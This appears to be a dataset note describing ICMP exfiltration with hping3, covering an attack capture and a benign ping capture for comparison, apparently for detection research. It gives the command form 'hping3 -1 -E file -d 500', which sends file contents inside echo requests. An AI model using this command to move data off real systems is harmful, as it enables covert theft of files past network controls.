# Mechanism: ICMP exfiltration with hping3 (T1048.003)

**Who is who:** `generator` = compromised host running hping3 3.0.0-alpha-2 (Kali), `victim` = the receiving host whose kernel answers echo (the attacker reads the data from a capture). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant H as hping3 -1 -E file -d 500
  participant R as receiver
  loop 12 packets, 0.5 s apart
    H->>R: ICMP echo request, data = next 500 bytes of the file
    R-->>H: echo reply (same data)
  end
```

A normal ping fills its data with a fixed pattern (Linux/BSD: timestamp then incrementing bytes; Windows: the alphabet). hping3 -E puts arbitrary file bytes there.

## attack.pcap

```mermaid
sequenceDiagram
  participant H as hping3
  participant R as receiver
  H->>R: 12 echo requests with CSV text
  R-->>H: replies
```

## benign.pcap

```mermaid
sequenceDiagram
  participant P as ping / scapy
  participant R as receiver
  P->>R: Linux 56/1200-byte, Windows 32-byte, BSD pings
  R-->>P: replies
```

## References

- [MITRE ATT&CK T1048.003](https://attack.mitre.org/techniques/T1048/003/)
- [hping3 manual](https://linux.die.net/man/8/hping3)
